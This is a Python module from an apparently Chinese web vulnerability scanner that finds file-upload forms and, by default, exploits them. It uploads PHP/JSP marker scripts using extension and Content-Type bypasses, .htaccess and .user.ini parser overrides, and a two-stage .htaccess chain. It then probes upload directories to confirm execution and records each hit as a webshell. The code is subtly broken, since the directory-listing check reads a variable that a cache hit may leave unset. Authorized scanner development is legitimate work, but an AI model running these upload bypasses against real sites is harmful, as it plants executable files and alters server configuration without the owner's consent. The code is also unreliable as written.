"""
文件上传 / WebShell 上传验证模块（主动，利用级）
Author: 火柴 | GitHub: huocai250

流程：
  1. 从首页/爬到的页面里找带 `<input type="file">` 的表单（字段名、action）；
  2. 用多种「扩展名 + Content-Type + 文件名截断」组合上传验证脚本；
  3. 从响应里抽取返回的文件 URL/路径，回连访问：
       - 命中执行标记 → 上传即执行，CRITICAL（等于拿到 WebShell）；
       - 只回显源码  → 上传成功但未解析，HIGH；
       - 仅 200/302  → 只确认存在上传点，MEDIUM。
`--upload-probe-only` 或 `--no-exploit` 时只做表单能力识别，不写入任何文件。
"""
import re
from urllib.parse import urljoin
from core.scanner import BaseScanner
from core.colors import log

FORM_RE = re.compile(r"<form\b[^>]*>(.*?)</form>", re.I | re.S)
INPUT_RE = re.compile(r"<input\b[^>]*>", re.I)
NAME_RE = re.compile(r"""name\s*=\s*["']?([\w\[\]\.\-]+)""", re.I)
ACTION_RE = re.compile(r"""action\s*=\s*["']?([^"'\s>]+)""", re.I)
TYPE_RE = re.compile(r"""type\s*=\s*["']?([\w\-]+)""", re.I)
URL_IN_BODY_RE = re.compile(
    r"""(?:https?://[^\s"'<>]+|/[^\s"'<>]*?)(?:\.(?:php\d?|phtml|pht|jsp|jspx|asp|aspx|ashx|war|jspf))\b""",
    re.I)
PATH_IN_BODY_RE = re.compile(
    r"""(?:https?://[^\s"'<>]+|/[^\s"'<>]*)/
       (?:uploads?|uploaded|files?|images?|img|media|static|assets|tmp|attach\w*)/
       [^\s"'<>]+""", re.I | re.X)

MARK = "wvs49ok"
PHP_SHELL = "<?php echo 'wvs'.(49).'ok'; ?>"
JSP_SHELL = '<% out.print("wvs"+49+"ok"); %>'

# (文件名, 内容, Content-Type)
VARIANTS = [
    ("wvs.php", PHP_SHELL, "application/x-php"),
    ("wvs.php.jpg", PHP_SHELL, "image/jpeg"),
    ("wvs.phtml", PHP_SHELL, "image/jpeg"),
    ("wvs.pHp", PHP_SHELL, "image/gif"),
    ("wvs.php5", PHP_SHELL, "application/octet-stream"),
    ("wvs.php.", PHP_SHELL, "image/png"),
    ("wvs.jsp", JSP_SHELL, "image/jpeg"),
    (".htaccess", "AddType application/x-httpd-php .wvs\n", "text/plain"),
    ("wvs.phar", PHP_SHELL, "application/octet-stream"),
    (".user.ini", "auto_prepend_file=wvs.png\n", "text/plain"),
]

SHELL_SNIFF = [
    "<?php", "<%", "wvs49ok", "@eval", "Runtime.getRuntime",
]

UPLOAD_PATHS = ["/upload", "/uploads", "/api/upload", "/file/upload",
                "/admin/upload", "/user/avatar", "/attachment/upload"]


class UploadScanner(BaseScanner):
    name = "upload"
    passive = False

    def run(self):
        exploit = getattr(self.config, "exploit", True)
        probe_only = getattr(self.config, "upload_probe_only", False)
        if not exploit or probe_only:
            log("INFO", "上传检测（仅识别表单能力，不写入文件）...")
        else:
            log("INFO", "文件上传 / WebShell 验证（利用级）...")

        forms = self._discover_forms()
        if not forms:
            log("INFO", "  未发现文件上传表单")
        for page, action, field, extra in forms:
            self._test(page, action, field, extra)

    # ---------- 表单发现 ----------

    def _discover_forms(self):
        pages = [self.target]
        for ip in self.ctx.injection_points[:40]:
            pages.append(ip["url"])
        seen, out = set(), []
        for page in pages:
            r = self.probe_get(page)
            if r is None or not r.text:
                continue
            for form_html, action in self._iter_forms(r.text, page):
                field, extra = self._file_field(form_html)
                if not field:
                    continue
                key = (action, field)
                if key in seen:
                    continue
                seen.add(key)
                out.append((page, action, field, extra))
        # 常见接口兜底
        for path in UPLOAD_PATHS:
            url = self.url(path)
            if all(url != a for _, a, _, _ in out):
                out.append((self.target, url, "file", {}))
        return out

    def _iter_forms(self, html, page):
        for m in FORM_RE.finditer(html):
            inner = m.group(1) or ""
            am = ACTION_RE.search(m.group(0)[:400])
            action = urljoin(page, am.group(1)) if am else page
            yield inner, action

    @staticmethod
    def _file_field(inner):
        """返回 (文件字段名, 其它普通字段 dict)。"""
        field = ""
        extra = {}
        for m in INPUT_RE.finditer(inner):
            tag = m.group(0)
            tm = TYPE_RE.search(tag)
            nm = NAME_RE.search(tag)
            if not nm:
                continue
            name = nm.group(1)
            if tm and tm.group(1).lower() == "file":
                field = field or name
            else:
                extra[name] = "wvs"
        return field, extra

    # ---------- 上传 ----------

    def _test(self, page, action, field, extra):
        exploit = getattr(self.config, "exploit", True)
        probe_only = getattr(self.config, "upload_probe_only", False)
        if not exploit or probe_only:
            self.add("文件上传", "LOW",
                     f"发现文件上传表单: 字段 '{field}' @ {action}（未提交任何文件）",
                     evidence=f"form action={action} field={field}",
                     url=action, confidence="信息",
                     tag=f"upload-form:{field}")
            return

        # v14: 两段式链 —— 先投 .htaccess 把 .wvs 映射为 PHP，再传 .wvs 并访问
        if self._two_stage(action, field, extra):
            return

        for filename, content, ctype in VARIANTS:
            data = dict(extra)
            files = {field: (filename, content.encode(), ctype)}
            r = self.post(action, data=data, files=files)
            if r is None:
                continue
            body = r.text or ""
            if r.status_code >= 400:
                continue
            candidates = self._candidates(body, filename, r)
            executed = False
            for cand in candidates:
                rr = self.get(cand)
                if rr is None or not rr.text:
                    continue
                if MARK in rr.text:
                    log("VULN", f"[上传-RCE] {filename} → {cand}")
                    self.add("文件上传", "CRITICAL",
                             f"上传 WebShell 并执行成功（{filename}）",
                             evidence=f"upload={action} file={filename}\n"
                                      f"url={cand}\n{MARK} 命中",
                             url=cand, confidence="确认")
                    self.ctx.store.add_shell(cand, "upload-webshell",
                                             note=f"{filename} @ {action}")
                    executed = True
                    break
                if any(s in rr.text for s in SHELL_SNIFF) and MARK not in rr.text:
                    self.add("文件上传", "HIGH",
                             f"上传成功但服务端未解析（{filename}）；若配合 .htaccess/"
                             "解析配置即可执行",
                             evidence=f"upload={action} file={filename} url={cand}",
                             url=cand, confidence="确认")
                    executed = True
                    break
            if executed:
                return
            if r.status_code in (200, 201, 302) and re.search(
                    r"(success|uploaded|ok|saved|上传成功)", body, re.I):
                self.add("文件上传", "MEDIUM",
                         f"上传接口接受文件（{filename}，未取回执行证据）",
                         evidence=f"upload={action} file={filename} "
                                  f"status={r.status_code}",
                         url=action, confidence="疑似")
                return

    def _two_stage(self, action, field, extra):
        """两段式上传：.htaccess 改解析规则 + 同名扩展名亲族文件。

        很多环境只允许上传 .jpg 之类扩展名，但念不住允许 .htaccess；
        把 .wvs 声明成 PHP 后再传脚本，比猜扩展名稳得多。
        """
        ht = self.post(action, data=dict(extra),
                       files={field: (".htaccess",
                                      b"AddType application/x-httpd-php .wvs\n",
                                      "text/plain")})
        if ht is None or ht.status_code >= 400:
            return False
        sh = self.post(action, data=dict(extra),
                       files={field: ("wvs_chain.wvs", PHP_SHELL.encode(),
                                      "application/octet-stream")})
        if sh is None or sh.status_code >= 400:
            return False
        for cand in self._candidates(sh.text or "", "wvs_chain.wvs"):
            rr = self.get(cand)
            if rr is not None and MARK in (rr.text or ""):
                log("VULN", f"[上传-RCE] 两段式链命中 {cand}")
                self.add("文件上传", "CRITICAL",
                         "两段式上传链成功：.htaccess 改写解析规则 + .wvs WebShell 执行",
                         evidence=f"upload={action}\nhtaccess=200\nshell={cand}\n{MARK} 命中",
                         url=cand, confidence="确认")
                self.ctx.store.add_shell(cand, "upload-htaccess-chain",
                                         note=f".htaccess + .wvs @ {action}")
                return True
        return False

    #: 常见上传落点（v14.1：覆盖到框架默认目录）
    DEFAULT_DIRS = (
        "/uploads/", "/upload/", "/files/", "/file/", "/images/", "/image/",
        "/media/", "/static/", "/assets/", "/tmp/", "/temp/", "/data/",
        "/data/upload/", "/userfiles/", "/attachment/", "/attachments/",
        "/public/", "/public/upload/", "/storage/", "/content/",
    )

    #: 响应里可能带出真实路径的 JSON 字段
    _PATH_KEYS = ("url", "path", "file", "filename", "location", "href",
                  "filepath", "filePath", "src", "download", "link")

    def _candidates(self, body, filename, resp=None):
        """从响应里抽取文件可访问地址 + 目录探测 + 常见猜测路径。

        v14.1 相比旧版多了三类来源：
        1. 响应头 Location / Content-Location（重定向式上传接口）；
        2. JSON 字段里的 url/path/file 等（前后端分离的上传接口）；
        3. 对每个候选目录做一次目录列表探测，命中文件名才排到前面。
        """
        cap = getattr(self.config, "max_endpoints", 120) or 120
        out = []
        base = re.sub(r"/[^/]*$", "/", self.target)

        # 1) 正文里的绝对/相对 URL
        for m in URL_IN_BODY_RE.finditer(body):
            u = m.group(0)
            out.append(u if u.startswith("http") else self.url(u))
        for m in PATH_IN_BODY_RE.finditer(body):
            u = m.group(0).strip()
            out.append(u if u.startswith("http") else self.url(u))

        # 2) 文件名直接出现在正文里（"文件名：xxx.php"）
        for m in re.finditer(r"[\w./-]*" + re.escape(filename), body):
            token = m.group(0)
            if not token:
                continue
            out.append(token if token.startswith("http") else self.url(
                token if token.startswith("/") else "/" + token))

        # 3) JSON 字段
        for key in UploadScanner._PATH_KEYS:
            for m in re.finditer(
                    r'"%s"\s*:\s*"([^"]{1,200})"' % re.escape(key), body):
                val = m.group(1).replace("\\/", "/")
                if filename not in val and not val.rstrip("/").endswith(
                        filename.split(".")[-1]):
                    # 接口只回传目录时，拼上文件名
                    val = val.rstrip("/") + "/" + filename
                out.append(val if val.startswith("http") else self.url(
                    val if val.startswith("/") else "/" + val))

        # 4) 响应头
        if resp is not None:
            for hname in ("Location", "Content-Location", "X-File-Path"):
                hv = resp.headers.get(hname)
                if hv:
                    out.append(hv if hv.startswith("http") else self.url(hv))

        # 5) 目录探测：先看目录列表里有没有刚刚的文件
        dirs = list(UploadScanner.DEFAULT_DIRS)
        for root in getattr(self.config, "webroots", []) or []:
            root = str(root).rstrip("/")
            dirs.append(root + "/" if root.startswith("/") else "/" + root + "/")
        found = []
        cache = getattr(self, "_listing_cache", None)
        if cache is None:
            cache = self._listing_cache = {}
        for d in dirs:
            key = self.url(d)
            if key in cache:
                text = cache[key]
            else:
                listing = self.get(key, allow_redirects=False)
                text = (listing.text or "") if listing is not None else ""
                cache[key] = text
            if not text:
                continue
            if listing is None or listing.status_code >= 400:
                continue
            text = listing.text or ""
            if filename in text or "Index of" in text or "Directory listing" in text:
                found.append(self.url(d + filename))

        # 6) 兜底猜测
        for d in dirs:
            out.append(self.url(d + filename))
        out.append(base + filename)

        seen, uniq = set(), []
        for u in found + out:                      # 目录探测命中的排最前
            if u and u not in seen:
                seen.add(u)
                uniq.append(u)
        # 目录探测命中优先，其次正文/JSON 抽出的地址，最后才是纯猜测；
        # 单次上传的错误猜测不该把请求预算打光（8 种后缀 × 120 候选会爆）。
        return uniq[:max(12, min(cap, 40))]
